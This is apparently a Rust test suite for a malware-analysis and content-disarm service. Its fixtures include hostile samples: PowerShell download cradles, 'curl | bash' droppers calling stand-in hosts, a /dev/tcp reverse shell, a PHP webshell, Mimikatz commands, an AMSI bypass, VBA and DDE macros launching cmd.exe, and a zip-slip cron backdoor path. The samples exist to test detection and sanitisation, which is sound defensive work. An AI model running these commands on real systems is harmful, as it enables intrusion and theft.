                svg("<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\"\n \
                     \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\">"),
                vec![],
            ),
            (
                "a.svg",
                svg("<!DOCTYPE svg SYSTEM \"http://a.example/a.dtd\">"),
                vec!["CDR-1"],
            ),
            (
                "a.svg",
                svg("<!DOCTYPE svg [<!ENTITY a \"b\">]>"),
                vec!["CDR-1"],
            ),
            ("a.eml", mail(&page(style)), vec![]),
            ("a.eml", mail(&page("<script>a()</script>")), vec!["CDR-3"]),
        ] {
            let request = make_request(
                name,
                content.clone().into_bytes(),
                Arc::new(NoopListLookup),
                Arc::new(DefaultSignatureProvider),
                false,
            );
            let out = cdr::CdrSanitizerService::new()
                .execute(&request)
                .await
                .unwrap();
            assert!(!out.sections.is_empty(), "{content}");
            assert_eq!(fired(&out), expected, "{content}");
        }
    }

    #[tokio::test]
    async fn ordinary_compressed_files_are_unpacked_and_not_called_bombs() {
        use flate2::{write::GzEncoder, Compression};
        let gzip = |data: &[u8]| {
            let mut gz = GzEncoder::new(Vec::new(), Compression::best());
            gz.write_all(data).unwrap();
            gz.finish().unwrap()
        };
        let reason = |out: &ServiceOutput| {
            let reason = out.temp_data_updates.get(SCAN_INCOMPLETE_KEY);
            reason.map(ToString::to_string).unwrap_or_default()
        };
        // Repeats too far apart for the compression to notice.
        let noise = |len: u32| -> Vec<u8> {
            (0..len / 4)
                .flat_map(|i| i.wrapping_mul(0x9E37_79B9).to_le_bytes())
                .collect()
        };

        // A log that says the same thing all day.
        let log = b"2026-01-01 00:00:00 INFO nothing happened\n".repeat(60_000);
        let packed = gzip(&log);
        assert!(log.len() > 100 * packed.len());
        let out = extracted("day.log.gz", packed.clone()).await;
        assert_eq!((fired(&out), reason(&out).as_str()), (vec![], ""));
        assert_eq!(out.extracted[0].data.len(), log.len());

        // Parts one after another, and zeros that fill up the block.
        let mut padded = [gzip(b"first "), gzip(b"second")].concat();
        padded.resize(2048, 0);
        let out = extracted("two.txt.gz", padded.clone()).await;
        assert_eq!((fired(&out), reason(&out).as_str()), (vec![], ""));
        assert_eq!(out.extracted[0].data.as_slice(), b"first second");
        padded.extend(b"something else");
        let out = extracted("two.txt.gz", padded).await;
        assert_eq!(fired(&out), ["EXT-4"]);
        assert!(reason(&out).contains("could not be unpacked"));

        // As large as a bomb, but not suspicious.
        let out = extracted("video.gz", gzip(&noise(26 << 20))).await;
        assert_eq!((fired(&out), reason(&out).as_str()), (vec![], ""));
        assert_eq!(out.extracted[0].data.len(), 26 << 20);

        // A backup of more than one member can hold.
        let tar = |sizes: &[(&str, u32)]| {
            let mut tar = tar::Builder::new(Vec::new());
            for (name, size) in sizes {
                let mut header = tar::Header::new_ustar();
                header.set_size(u64::from(size / 4 * 4));
                header.set_mode(0o644);
                tar.append_data(&mut header, name, noise(*size).as_slice())
                    .unwrap();
            }
            tar.into_inner().unwrap()
        };
        let backup = tar(&[
            ("a.bin", 12 << 20),
            ("b.bin", 12 << 20),
            ("c.bin", 12 << 20),
        ]);
        let out = extracted("backup.tar.gz", gzip(&backup)).await;
        assert_eq!((fired(&out), reason(&out).as_str()), (vec![], ""));
        assert_eq!(out.extracted.len(), 3);

        // What comes after a damaged entry was not looked at.
        let mut damaged = tar(&[("a.bin", 4096), ("b.bin", 4096)]);
        damaged[512 + 4096 + 148] ^= 1;
        let out = extracted("a.tar", damaged).await;
        assert_eq!((fired(&out), out.extracted.len()), (vec!["EXT-4"], 1));
        assert!(reason(&out).contains("damaged"), "{}", reason(&out));
    }

    #[tokio::test]
    async fn extract_unpacks_zip_with_nested_executable_and_blocks_gzip_bomb() {
        let svc = ExtractService::new();
        let pe = make_rich_pe32();
        let zip_bytes = make_zip(&[
            ("notes/readme.txt", b"hello from archive"),
            ("payload.exe", &pe),
        ]);
        let req = make_request(
            "bundle.zip",
            zip_bytes,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = svc.execute(&req).await.unwrap();
        assert_eq!(out.extracted.len(), 2);
        assert_eq!(out.extracted[0].name, "notes_readme.txt");
        assert_eq!(out.extracted[1].name, "payload.exe");
        assert!(out
            .sections
            .iter()
            .any(|s| s.body_format == BodyFormat::Table));
        assert!(out
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("EXT-3")));
        assert_eq!(out.total_score(), 250);

        // Test .tar.gz extraction
        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            let content = b"#!/bin/bash\necho hi\n";
            let mut header = tar::Header::new_gnu();
            header.set_size(content.len() as u64);
            header.set_mode(0o755);
            header.set_cksum();
            builder
                .append_data(&mut header, "run.sh", &content[..])
                .unwrap();
            builder.finish().unwrap();
        }
        let mut gz = GzEncoder::new(Vec::new(), Compression::default());
        gz.write_all(&tar_buf).unwrap();
        let targz = gz.finish().unwrap();

        let req_tgz = make_request(
            "drop.tar.gz",
            targz,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_tgz = svc.execute(&req_tgz).await.unwrap();
        assert_eq!(out_tgz.extracted.len(), 1);
        assert_eq!(out_tgz.extracted[0].name, "run.sh");

        // More than can be inspected, from next to nothing.
        let zeros = vec![0u8; 26 * 1024 * 1024];
        let mut gz_bomb = GzEncoder::new(Vec::new(), Compression::best());
        gz_bomb.write_all(&zeros).unwrap();
        let bomb_bytes = gz_bomb.finish().unwrap();
        let req_bomb = make_request(
            "bomb.gz",
            bomb_bytes,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_bomb = svc.execute(&req_bomb).await.unwrap();
        assert!(out_bomb.extracted.is_empty());
        assert!(out_bomb
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("EXT-2")));
        assert_eq!(out_bomb.total_score(), 500);
    }

    #[tokio::test]
    async fn characterize_detects_high_entropy_and_extension_masquerading() {
        let svc = CharacterizeService::new();

        // 1. High-entropy buffer (all 256 byte values repeated -> entropy 8.0)
        let mut high = Vec::with_capacity(2048);
        for _ in 0..8 {
            for b in 0u8..=255 {
                high.push(b);
            }
        }
        let req_hi = make_request(
            "packed.bin",
            high,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_hi = svc.execute(&req_hi).await.unwrap();
        assert!(out_hi
            .sections
            .iter()
            .any(|s| s.body_format == BodyFormat::KeyValue));
        let graph = out_hi
            .sections
            .iter()
            .find(|s| s.body_format == BodyFormat::GraphData)
            .expect("expected GRAPH_DATA section");
        let parsed_graph: serde_json::Value =
            serde_json::from_str(graph.body.as_deref().unwrap()).unwrap();
        assert_eq!(parsed_graph["type"], "colormap");
        assert_eq!(parsed_graph["data"]["values"].as_array().unwrap().len(), 24);
        assert_eq!(graph.heuristic.as_ref().unwrap().heur_id, "CHAR-1");
        assert_eq!(out_hi.total_score(), 150);

        // 2. Masquerading: PE executable named "invoice.pdf"
        let pe = make_rich_pe32();
        let req_masq = make_request(
            "invoice.pdf",
            pe,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_masq = svc.execute(&req_masq).await.unwrap();
        assert!(out_masq
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("CHAR-2")));
        assert!(out_masq.total_score() >= 300);
    }

    #[tokio::test]
    async fn binary_inspector_parses_pe_and_elf_and_triggers_all_heuristics() {
        let svc = BinaryInspectorService::new();

        // 1. PE32 with UPX0 RWX section + injection, evasion, network imports
        let pe = make_rich_pe32();
        let req_pe = make_request(
            "dropper.exe",
            pe,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_pe = svc.execute(&req_pe).await.unwrap();
        let heur_ids: Vec<&str> = out_pe
            .sections
            .iter()
            .filter_map(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()))
            .collect();
        assert!(
            heur_ids.contains(&"BIN-1"),
            "expected BIN-1, got {heur_ids:?}"
        );
        assert!(
            heur_ids.contains(&"BIN-2"),
            "expected BIN-2, got {heur_ids:?}"
        );
        assert!(
            heur_ids.contains(&"BIN-3"),
            "expected BIN-3, got {heur_ids:?}"
        );
        assert!(
            heur_ids.contains(&"BIN-4"),
            "expected BIN-4, got {heur_ids:?}"
        );
        assert_eq!(out_pe.total_score(), 300 + 500 + 250 + 150);

        // 2. ELF64 with RWX .text section
        let elf = make_rwx_elf64();
        let req_elf = make_request(
            "implant.elf",
            elf,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_elf = svc.execute(&req_elf).await.unwrap();
        let elf_heurs: Vec<&str> = out_elf
            .sections
            .iter()
            .filter_map(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()))
            .collect();
        assert!(elf_heurs.contains(&"BIN-1"), "expected BIN-1 on RWX ELF");
        assert!(out_elf
            .sections
            .iter()
            .any(|s| s.body_format == BodyFormat::KeyValue));
    }

    #[tokio::test]
    async fn frankenstrings_decodes_powershell_base64_xor_and_iocs() {
        let svc = FrankenStringsService::new();

        // Build UTF-16LE base64 PowerShell command
        let ps_inner = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')";
        let utf16_bytes: Vec<u8> = ps_inner
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16_bytes);

        let mut payload = format!(
            "powershell.exe -EncodedCommand {b64}\n\
             HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater\n\
             contact: operator@c2-node.evil\n\
             internal: 192.168.1.50\n"
        )
        .into_bytes();

        // Append XOR-encoded C2 URL (key 0x42)
        payload.push(0x00);
        let xor_plain = b"https://c2-hidden.evil/beacon";
        for &b in xor_plain {
            payload.push(b ^ 0x42);
        }
        payload.push(0x00);

        let req = make_request(
            "loader.ps1",
            payload,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = svc.execute(&req).await.unwrap();
        let heur_ids: Vec<&str> = out
            .sections
            .iter()
            .filter_map(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()))
            .collect();
        assert!(heur_ids.contains(&"FS-1"), "missing FS-1: {heur_ids:?}");
        assert!(heur_ids.contains(&"FS-2"), "missing FS-2: {heur_ids:?}");
        assert!(heur_ids.contains(&"FS-3"), "missing FS-3: {heur_ids:?}");
        assert!(heur_ids.contains(&"FS-4"), "missing FS-4: {heur_ids:?}");

        // Verify RFC1918 IP was filtered out while public IP was tagged
        let all_ips: Vec<&String> = out
            .sections
            .iter()
            .filter_map(|s| s.tags.get("network.static.ip"))
            .flatten()
            .collect();
        assert!(all_ips.iter().any(|ip| ip.as_str() == "198.51.100.42"));
        assert!(!all_ips.iter().any(|ip| ip.as_str() == "192.168.1.50"));

        // Verify XOR-recovered URL was also extracted as an IOC
        let all_uris: Vec<&String> = out
            .sections
            .iter()
            .filter_map(|s| s.tags.get("network.static.uri"))
            .flatten()
            .collect();
        assert!(all_uris
            .iter()
            .any(|u| u.contains("https://c2-hidden.evil/beacon")));
    }

    #[tokio::test]
    async fn yara_scanner_matches_eicar_and_custom_hex_regex_conditions() {
        let svc = YaraScannerService::new();

        // 1. Standard 68-byte EICAR test string
        let eicar =
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec();
        assert_eq!(eicar.len(), 68);
        let req_eicar = make_request(
            "eicar.com",
            eicar,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_eicar = svc.execute(&req_eicar).await.unwrap();
        assert!(!out_eicar.sections.is_empty(), "expected EICAR YARA match");
        assert!(out_eicar
            .sections
            .iter()
            .any(|s| s.title_text.contains("EICAR_Test_File")));
        assert_eq!(out_eicar.total_score(), 1000);
        let sec = &out_eicar.sections[0];
        assert_eq!(sec.heuristic.as_ref().unwrap().heur_id, "YARA-1");
        assert!(sec.tags.contains_key("file.rule.yara"));
        assert!(sec.tags.contains_key("attribution.implant"));

        // 2. Custom YARA rule exercising hex wildcards, regex, wide, prefix quantifier, not, filesize
        let custom_sig = Signature {
            id: "custom_1".to_string(),
            signature_id: "custom_1".to_string(),
            name: "Custom_MultiFeature".to_string(),
            source: "unit_test".to_string(),
            sig_type: "yara".to_string(),
            data: r#"
                rule Custom_MultiFeature : test custom {
                    meta:
                        description = "Tests hex wildcards, regex, wide, prefix quantifiers, and filesize"
                        score = 650
                        mitre_attack = "T1055, T1027"
                        implant = "TestImplant"
                    strings:
                        $hdr = { 4D 5A ?? 00 }
                        $s_re = /cmd\.exe\s+\/c/i
                        $s_wide = "SecretBeacon" wide nocase
                        $benign = "NEVER_PRESENT"
                    condition:
                        $hdr and 2 of ($s_*) and not $benign and filesize < 10KB
                }
            "#
            .to_string(),
            status: SignatureStatus::Deployed,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            author: None,
            description: None,
            last_modified: Utc::now(),
            order: 1,
            stats: Stats::default(),
        };

        let mut sample = vec![0x4D, 0x5A, 0x90, 0x00];
        sample.extend_from_slice(b" padding CMD.EXE /c whoami ");
        for b in b"secretbeacon" {
            sample.push(*b);
            sample.push(0x00);
        }

        let req_custom = make_request(
            "custom.bin",
            sample,
            Arc::new(NoopListLookup),
            Arc::new(StaticSignatureProvider::new(vec![custom_sig])),
            false,
        );
        let out_custom = svc.execute(&req_custom).await.unwrap();
        assert_eq!(out_custom.sections.len(), 1);
        assert_eq!(out_custom.total_score(), 650);
        let h = out_custom.sections[0].heuristic.as_ref().unwrap();
        assert_eq!(h.attack_ids, vec!["T1055", "T1027"]);
    }

    #[tokio::test]
    async fn script_doc_analyzer_detects_pdf_js_html_shell_and_office_macros() {
        let svc = ScriptDocAnalyzerService::new();

        // 1. PDF with /JavaScript, /OpenAction, /URI
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /OpenAction 2 0 R /JavaScript << /JS (app.alert(1)) >> /URI (https://phish.test/login) >>\nendobj\n%%EOF".to_vec();
        let req_pdf = make_request(
            "invoice.pdf",
            pdf,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_pdf = svc.execute(&req_pdf).await.unwrap();
        assert_eq!(out_pdf.total_score(), 350);
        assert_eq!(
            out_pdf.sections[0].heuristic.as_ref().unwrap().heur_id,
            "SCR-1"
        );
        assert!(out_pdf.sections[0]
            .tags
            .get("network.static.uri")
            .unwrap()
            .contains(&"https://phish.test/login".to_string()));

        // 2. Obfuscated HTML/JS
        let html = b"<html><body><iframe style=\"display:none\" src=\"x\"></iframe><script>eval(atob('YWxlcnQoMSk='))</script></body></html>".to_vec();
        let req_html = make_request(
            "landing.html",
            html,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_html = svc.execute(&req_html).await.unwrap();
        assert!(out_html
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("SCR-2")));

        // 3. Suspicious PowerShell / Python script
        let py = b"#!/usr/bin/env python3\nimport os, base64\nos.system('curl http://bad.test/a.sh | bash')\n".to_vec();
        let req_py = make_request(
            "dropper.py",
            py,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_py = svc.execute(&req_py).await.unwrap();
        assert!(out_py
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("SCR-3")));

        // 4. Office OLE document with VBA AutoOpen + WScript.Shell
        let mut ole = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
        ole.extend_from_slice(
            b"\0VBA\0Sub AutoOpen()\nCreateObject(\"WScript.Shell\").Run \"cmd.exe\"\nEnd Sub\n",
        );
        let req_ole = make_request(
            "report.doc",
            ole,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_ole = svc.execute(&req_ole).await.unwrap();
        assert!(out_ole
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("SCR-4")));
        assert_eq!(out_ole.total_score(), 500);

        // 5. OOXML .docx with vbaProject.bin + external template relationship
        let docx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/document.xml", b"<w:document/>"),
            ("word/vbaProject.bin", b"VBA AutoOpen WScript.Shell"),
            (
                "word/_rels/settings.xml.rels",
                br#"<Relationships><Relationship TargetMode="External" Target="https://evil.test/template.dotm"/></Relationships>"#,
            ),
        ]);
        let req_docx = make_request(
            "invoice.docx",
            docx,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_docx = svc.execute(&req_docx).await.unwrap();
        assert!(out_docx
            .sections
            .iter()
            .any(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()) == Some("SCR-4")));
        assert!(out_docx.sections[0]
            .tags
            .get("network.static.uri")
            .unwrap()
            .contains(&"https://evil.test/template.dotm".to_string()));
    }

    #[tokio::test]
    async fn yara_builtin_rules_fire_on_real_samples_and_stay_quiet_on_benign_text() {
        let svc = YaraScannerService::new();
        let prov: Arc<dyn SignatureProvider> = Arc::new(DefaultSignatureProvider);
        let lists: Arc<dyn ListLookup> = Arc::new(NoopListLookup);

        // Benign plain text should trigger zero rules
        let benign = make_request(
            "readme.txt",
            b"Quarterly meeting notes: review roadmap and team milestones.".to_vec(),
            lists.clone(),
            prov.clone(),
            false,
        );
        let benign_out = svc.execute(&benign).await.unwrap();
        assert!(
            benign_out.sections.is_empty(),
            "benign text false-positived"
        );

        // Targeted checks for built-in rules
        let cases: &[(&str, &[u8], &str)] = &[
            (
                "cradle.ps1",
                b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')",
                "PowerShell_Download_Cradle",
            ),
            (
                "rev.sh",
                b"bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
                "Reverse_Shell_Patterns",
            ),
            (
                "shell.php",
                b"<?php eval($_POST['cmd']); ?>",
                "Webshell_PHP_ASP_JSP",
            ),
            (
                "dump.txt",
                b"privilege::debug\nsekurlsa::logonpasswords\n",
                "Credential_Dumper_Mimikatz_LSASS",
            ),
            (
                "READ_ME.txt",
                b"ALL YOUR FILES ARE ENCRYPTED! Send 0.5 Bitcoin via Tor Browser.",
                "Ransomware_Note_Indicators",
            ),
            (
                "drop.sh",
                b"curl -fsSL http://evil.test/s.sh | bash",
                "Encoded_Bash_Dropper",
            ),
            (
                "smuggle.html",
                b"<script>const b = new Blob([atob('AAAA')]); URL.createObjectURL(b);</script>",
                "HTML_Smuggling_Dropper",
            ),
            (
                "amsi.ps1",
                b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
                "Windows_AMSI_ETW_Bypass",
            ),
        ];

        for &(fname, bytes, expected_rule) in cases {
            let req = make_request(fname, bytes.to_vec(), lists.clone(), prov.clone(), false);
            let out = svc.execute(&req).await.unwrap();
            assert!(
                out.sections
                    .iter()
                    .any(|s| s.title_text.contains(expected_rule)),
                "expected rule {expected_rule} to match {fname}, got {:?}",
                out.sections
                    .iter()
                    .map(|s| &s.title_text)
                    .collect::<Vec<_>>()
            );
        }
    }

    #[tokio::test]
    async fn extract_sanitizes_path_traversal_and_decodes_embedded_base64() {
        let svc = ExtractService::new();

        // Path traversal member in ZIP
        let zip_trav = make_zip(&[("../../etc/cron.d/backdoor", b"echo pwned")]);
        let req_trav = make_request(
            "slip.zip",
            zip_trav,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_trav = svc.execute(&req_trav).await.unwrap();
        assert_eq!(out_trav.extracted.len(), 1);
        assert!(!out_trav.extracted[0].name.contains(".."));
        assert!(!out_trav.extracted[0].name.starts_with('/'));
        assert!(out_trav.sections[0].tags.contains_key("file.name.anomaly"));

        // Embedded Base64 script payload
        let inner = "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://stage.evil/a.ps1')";
        let b64 = base64::engine::general_purpose::STANDARD.encode(inner.as_bytes());
        let wrapper = format!("# stage1\n$payload = '{b64}'\n");
        let req_b64 = make_request(
            "stage1.ps1",
            wrapper.into_bytes(),
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_b64 = svc.execute(&req_b64).await.unwrap();
        assert_eq!(out_b64.extracted.len(), 1);
        assert_eq!(out_b64.extracted[0].data, inner.as_bytes());
    }

    #[test]
    fn sdk_builders_compose_nested_sections_and_scores() {
        let sub = SectionBuilder::new("Child Finding")
            .json(&serde_json::json!({"ok": true}))
            .heuristic(gantry_models::SectionHeuristic {
                heur_id: "SDK-1".to_string(),
                name: "Child".to_string(),
                score: 120,
                signatures: BTreeMap::new(),
                attack_ids: vec!["T1027".to_string()],
                description: None,
                signature_id: None,
            })
            .tag("file.behavior", "nested")
            .build();

        let root = SectionBuilder::new("Parent")
            .text("summary line")
            .subsection(sub)
            .build();

        let out = ResultBuilder::new()
            .section(root)
            .temp_data("seen", serde_json::json!(true))
            .build();

        assert_eq!(out.total_score(), 120);
        assert_eq!(out.sections.len(), 1);
        assert_eq!(out.sections[0].subsections.len(), 1);
        assert_eq!(out.temp_data_updates["seen"], serde_json::json!(true));
    }

    #[tokio::test]
    async fn cdr_disarms_ooxml_docm_into_valid_clean_docx() {
        let content_types = r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
</Types>"#;

        let rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>
</Relationships>"#;

        let doc_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Quarterly Invoice</w:t></w:r></w:p>
    <w:p><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/c calc"</w:instrText></w:r></w:p>
    <ddeLink ddeService="cmd" ddeTopic="/c calc"/>
  </w:body>
</w:document>"#;

        let docm = make_zip(&[
            ("[Content_Types].xml", content_types.as_bytes()),
            ("word/document.xml", doc_xml.as_bytes()),
            ("word/_rels/document.xml.rels", rels.as_bytes()),
            ("word/vbaProject.bin", b"FAKE_VBA_MACRO_BYTES"),
            ("word/activeX/activeX1.bin", b"FAKE_ACTIVEX"),
            ("word/embeddings/oleObject1.bin", b"FAKE_OLE_PAYLOAD"),
        ]);

        let report = disarm_bytes(&docm, "document/office/word", "invoice.docm");
        assert!(report.supported);
        assert!(report.modified);
        assert_eq!(report.engine, "ooxml-cdr");
        assert_eq!(report.sanitized_filename, "invoice.docx");
        assert_eq!(
            report.mime,
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document"
        );
        assert!(report.disarmed_items.iter().any(|i| i.code == "OOXML-VBA"));
        assert!(report
            .disarmed_items
            .iter()
            .any(|i| i.code == "OOXML-EXTREL"));
        assert!(report.disarmed_items.iter().any(|i| i.code == "OOXML-OLE"));
        assert!(report
            .disarmed_items
            .iter()
            .any(|i| i.code == "OOXML-ACTIVEX"));
        assert!(report.disarmed_items.iter().any(|i| i.code == "OOXML-DDE"));

        // Verify output is a valid ZIP without any stripped entries and rewritten XML
        let mut clean_zip = zip::ZipArchive::new(Cursor::new(&report.sanitized_bytes))
            .expect("sanitized output must be a valid ZIP");
        let mut names = Vec::new();
        for i in 0..clean_zip.len() {
            names.push(clean_zip.by_index(i).unwrap().name().unwrap().to_string());
        }
        assert!(names.contains(&"[Content_Types].xml".to_string()));
        assert!(names.contains(&"word/document.xml".to_string()));
        assert!(!names.iter().any(|n| n.contains("vbaProject")));
        assert!(!names.iter().any(|n| n.contains("activeX")));
        assert!(!names.iter().any(|n| n.contains("oleObject")));

        use std::io::Read as _;
        let mut ct_out = String::new();
        clean_zip
            .by_name("[Content_Types].xml")
            .unwrap()
            .read_to_string(&mut ct_out)
            .unwrap();
        assert!(!ct_out.contains("macroEnabled"));
        assert!(!ct_out.contains("vbaProject"));
        assert!(ct_out.contains("wordprocessingml.document.main+xml"));

        let mut rels_out = String::new();
        clean_zip
            .by_name("word/_rels/document.xml.rels")
            .unwrap()
            .read_to_string(&mut rels_out)
            .unwrap();
        assert!(!rels_out.contains("TargetMode=\"External\""));
        assert!(!rels_out.contains("vbaProject"));
        assert!(rels_out.contains("styles.xml"));

        let mut doc_out = String::new();
        clean_zip
            .by_name("word/document.xml")
            .unwrap()
            .read_to_string(&mut doc_out)
            .unwrap();
        assert!(doc_out.contains("Quarterly Invoice"));
        assert!(!doc_out.contains("DDEAUTO"));
        assert!(!doc_out.contains("ddeLink"));

        // Run through CdrSanitizerService and verify supplementary artifact + TABLE + heuristics
        let svc = CdrSanitizerService::new();
        let req = make_request(
            "invoice.docm",
            docm,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = svc.execute(&req).await.unwrap();
        assert_eq!(out.extracted.len(), 1);
        assert!(out.extracted[0].is_supplementary);
        assert_eq!(out.extracted[0].name, "sanitized_invoice.docx");
        assert!(out
            .sections
            .iter()
            .any(|s| s.body_format == BodyFormat::Table));
        assert!(out.total_score() >= 350);
    }

    #[tokio::test]
    async fn cdr_disarms_malicious_pdf_including_hex_obfuscation() {
        let pdf = b"POLYGLOT_PREFIX%PDF-1.7\n\
1 0 obj\n\
<< /Type /Catalog /Pages 3 0 R /OpenAction 2 0 R /Names << /EmbeddedFiles 4 0 R >> >>\n\
endobj\n\
2 0 obj\n\
<< /S /J#61vaScript /JS (app.alert('pwned')) /Launch (cmd.exe /c calc) >>\n\
endobj\n\
3 0 obj\n\
<< /Type /Pages /Count 0 /Kids [] >>\n\
endobj\n\
%%EOF"
            .to_vec();

        let report = disarm_bytes(&pdf, "document/pdf", "evil.pdf");
        assert!(report.supported);
        assert!(report.modified);
        assert_eq!(report.engine, "pdf-cdr");
        assert!(report.sanitized_bytes.starts_with(b"%PDF-1.7"));

        let clean_str = String::from_utf8_lossy(&report.sanitized_bytes);
        assert!(
            clean_str.contains("/Type /Catalog") || clean_str.contains("/Type/Catalog"),
            "expected Catalog object in rebuilt PDF: {clean_str}"
        );
        assert!(
            clean_str.contains("/Type /Pages") || clean_str.contains("/Type/Pages"),
            "expected Pages object in rebuilt PDF: {clean_str}"
        );
        assert!(!clean_str.contains("/JavaScript"));
        assert!(!clean_str.contains("/J#61vaScript"));
        assert!(!clean_str.contains("/JS"));
        assert!(!clean_str.contains("/OpenAction"));
        assert!(!clean_str.contains("/Launch"));
        assert!(!clean_str.contains("/EmbeddedFiles"));
        assert!(!clean_str.contains("app.alert"));

        assert!(
            report
                .disarmed_items
                .iter()
                .any(|i| matches!(i.code.as_str(), "PDF-ACTION" | "PDF-OPENACTION")),
            "expected PDF action item, got: {:?}",
            report.disarmed_items
        );
        assert!(
            report
                .disarmed_items
                .iter()
                .any(|i| i.code == "PDF-EMBEDDED"),
            "expected PDF-EMBEDDED item, got: {:?}",
            report.disarmed_items
        );
        assert!(
            report
                .disarmed_items
                .iter()
                .any(|i| matches!(i.code.as_str(), "PDF-JS" | "PDF-PRUNE" | "PDF-HEXNAME")),
            "expected JS/prune/hexname item, got: {:?}",
            report.disarmed_items
        );

        let svc = CdrSanitizerService::new();
        let req = make_request(
            "evil.pdf",
            pdf,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = svc.execute(&req).await.unwrap();
        assert_eq!(out.extracted.len(), 1);
        assert!(out.extracted[0].is_supplementary);
        assert!(out.total_score() >= 400);
    }

    #[test]
    fn cdr_disarms_html_and_svg_active_elements() {
        let html = br#"<!DOCTYPE html>
<html>
<body onload="steal()">
  <h1>Safe Heading</h1>
  <script>alert('xss')</script>
  <iframe src="https://evil.test/frame"></iframe>
  <object data="malware.swf"></object>
  <embed src="bad.bin" />
  <a href="javascript:alert(1)" onclick="evil()">Click</a>
  <a href="https://example.com">Benign</a>
</body>
</html>"#;

        let report_html = disarm_bytes(html, "code/html", "landing.html");
        assert!(report_html.supported);
        assert!(report_html.modified);
        assert_eq!(report_html.engine, "html-svg-cdr");
        let clean_html = String::from_utf8_lossy(&report_html.sanitized_bytes);
        assert!(clean_html.contains("Safe Heading"));
        assert!(clean_html.contains("https://example.com"));
        assert!(!clean_html.to_ascii_lowercase().contains("<script"));
        assert!(!clean_html.to_ascii_lowercase().contains("<iframe"));
        assert!(!clean_html.to_ascii_lowercase().contains("<object"));
        assert!(!clean_html.to_ascii_lowercase().contains("<embed"));
        assert!(!clean_html.to_ascii_lowercase().contains("onload="));
        assert!(!clean_html.to_ascii_lowercase().contains("onclick="));
        assert!(!clean_html.to_ascii_lowercase().contains("javascript:"));

